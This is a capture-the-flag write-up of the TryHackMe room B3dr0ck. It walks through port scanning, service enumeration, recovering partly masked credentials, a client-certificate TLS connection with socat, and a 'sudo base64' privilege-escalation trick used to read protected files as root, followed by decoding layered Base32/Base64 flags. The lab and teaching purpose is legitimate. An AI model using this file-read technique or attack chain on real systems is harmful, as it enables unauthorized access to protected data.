# TryHackMe: B3dr0ck — Write-Up

**Author:** sahal 

**Target:** `10.201.69.205`  

**Room:** [B3dr0ck]( https://tryhackme.com/room/b3dr0ck) .

**Category:** Linux, enumeration, TLS/client certificates, privilege escalation  

**Scope:** Authorized TryHackMe lab environment only  

> **Redaction note:** Sensitive tails are replaced with `****` in this copy. The Base32/Base64 artifacts are truncated the same way because they decode back to the masked flag.

---

## 1. Executive Summary

I approached the B3dr0ck room as a black-box assessment. Initial port scanning revealed several exposed services, including SSH, two HTTP-related services, a custom chat service, and an unidentified high-port TLS service. Enumeration of the web and chat services provided credential material and references to Fred’s certificate/CSR data.

The key attack path was:

1. Enumerate the target with Nmap.
2. Investigate HTTP and custom services on ports `80`, `4040`, and `9009`.
3. Recover Barney’s credential material and Fred’s CSR/password.
4. Build the client certificate/key files required for mutual TLS.
5. Connect to port `54321` using `socat`.
6. Use a permitted `sudo base64` file-read primitive to access protected files.
7. Decode layered Base32/Base64 data and recover the final values.

The room demonstrated the importance of checking non-standard TLS services, validating custom service behavior, and auditing seemingly harmless `sudo` permissions.

---

## 2. Reconnaissance

I started with a full service/version scan of the target:

```bash
nmap -sC -sV -p- -oA nmap/b3dr0ck 10.201.69.205
```

The scan returned the following open ports:

```text
PORT      STATE SERVICE
22/tcp    open  ssh
80/tcp    open  http
4040/tcp  open  yo-main
9009/tcp  open  pichat
54321/tcp open  unknown
```

SSH on port `22` was expected, but ports `4040`, `9009`, and `54321` stood out. Nmap could not fully identify `54321`, which suggested a custom or TLS-wrapped service. I kept that port in mind for later once I had more credential/certificate information.

---

## 3. Service Enumeration

I manually probed the web services and the chat service. The HTTP services on `80` and `4040` were useful for theme-related hints and exposed files, while the `pichat` service on `9009` provided credential-related information.

From this stage, I recorded the following credential pair:

```text
username: barney
password: d1ad7c0a3805955a35eb260dab41****
```

Because the password field was a 32-character hexadecimal string, I preserved it exactly as returned by the service and treated it as the authentication token for the next stage.

I also identified references to Fred’s certificate material and the password associated with it:

```text
fred password: YabbaDabbaD****
```

This became important for the TLS service on port `54321`.

---

## 4. Preparing the Client Certificate Material

The service on port `54321` required a valid client certificate and private key. Based on the enumeration notes, I used the available CSR material and extracted/generated the required PEM components with:

```bash
sudo certutil -a fred.csr.pem
```

Fred’s password was needed for the key material:

```text
YabbaDabbaD****
```

After this step, I had the two files expected by `socat`:

```text
cert  -> client certificate
rsa   -> private key
```

I confirmed both files were available in my working directory before attempting the TLS connection.

---

## 5. Connecting to the TLS Service on Port 54321

Because the service was SSL/TLS-wrapped and used a lab/self-signed certificate chain, I connected with certificate verification disabled. In a production environment this would not be appropriate, but it was acceptable inside the isolated CTF lab.

```bash
socat stdio ssl:10.201.69.205:54321,cert=cert,key=rsa,verify=0
```

Once the TLS handshake succeeded, the service prompted for credentials. I supplied the Barney credential recovered earlier:

```text
username: barney
password: d1ad7c0a3805955a35eb260dab41****
```

This confirmed that the client certificate and the recovered credential were both required. After authentication, I had the foothold needed to continue with local enumeration and privilege escalation.

---

## 6. Local Enumeration and `sudo` Abuse

After obtaining a shell on the target, I checked my effective privileges:

```bash
sudo -l
```

The relevant finding was that `base64` could be executed with `sudo`. This is a classic arbitrary file-read primitive: root reads the file and outputs Base64, then I decode it locally.

I used the following pattern:

```bash
LFILE=/path/to/protected/file
sudo base64 "$LFILE" | base64 --decode
```

This allowed me to read protected files without needing a full root shell. The output from one of the protected files was not plaintext; it was another encoded layer.

---

## 7. Decoding the Encoded Artifact

The file-read output produced the following Base32 blob (tail masked):

```text
LFKEC52ZKRCXSWKXIZVU43KJGNMXURJSLFWVS52OPJAXUTLN****
```

I decoded it in stages. The unmasked blob was used during the room; the value below is the redacted copy:

```bash
B32='LFKEC52ZKRCXSWKXIZVU43KJGNMXURJSLFWVS52OPJAXUTLN****'  # tail masked
printf '%s' "$B32" | base32 -d
```

That produced an intermediate Base64 string (tail masked):

```text
YTAwYTEyYWFkNmI3YzE2YmYwNzAzMmJk****
```

Decoding it gave:

```bash
B64='YTAwYTEyYWFkNmI3YzE2YmYwNzAzMmJk****'  # tail masked
printf '%s' "$B64" | base64 -d
```

Output:

```text
a00a12aad6b7c16bf07032bd05a3****
```

The decoded output also contained a trailing newline from the final Base64 character; after trimming it, the visible hex value was the masked string above.

The final recovered value from the room was:

```text
flintstonesvita****
```

---

## 8. Recovered Artifacts

| Item | Value |
|---|---|
| Target IP | `10.201.69.205` |
| SSH port | `22/tcp` |
| HTTP ports | `80/tcp`, `4040/tcp` |
| Custom chat port | `9009/tcp` |
| TLS service | `54321/tcp` |
| Barney username | `barney` |
| Barney password token | `d1ad7c0a3805955a35eb260dab41****` |
| Fred password | `YabbaDabbaD****` |
| Decoded flag/value | `a00a12aad6b7c16bf07032bd05a3****` |
| Final recovered value | `flintstonesvita****` |

---

## 9. Attack Path Summary

```text
Nmap scan
  -> HTTP / custom service enumeration
  -> Barney credential + Fred CSR/password discovery
  -> client certificate/key generation
  -> socat mTLS connection to 54321
  -> sudo base64 file-read primitive
  -> Base32 -> Base64 -> plaintext decoding
  -> final recovered values
```

---

## 10. Lessons Learned

This room reinforced several practical points:

- High, unidentified ports should always be revisited after credential or certificate discovery.
- A service may be reported as `unknown` by Nmap simply because it requires TLS or client authentication before responding normally.
- Mutual TLS can be part of the exploitation path, not just a defensive control.
- `sudo` permissions on simple binaries such as `base64` can still lead to arbitrary file reads.
- CTF data is often hidden behind multiple encoding layers, so I made sure to decode one layer at a time rather than assuming the first output was final.

---

## Appendix: Commands Used

```bash
nmap -sC -sV -p- -oA nmap/b3dr0ck 10.201.69.205

sudo certutil -a fred.csr.pem

socat stdio ssl:10.201.69.205:54321,cert=cert,key=rsa,verify=0

sudo -l

LFILE=/path/to/protected/file
sudo base64 "$LFILE" | base64 --decode

# Public/redacted copy — the unmasked artifact was used during the room
printf '%s' 'LFKEC52ZKRCXSWKXIZVU43KJGNMXURJSLFWVS52OPJAXUTLN****' | base32 -d

# Public/redacted copy — the unmasked artifact was used during the room
printf '%s' 'YTAwYTEyYWFkNmI3YzE2YmYwNzAzMmJk****' | base64 -d
```
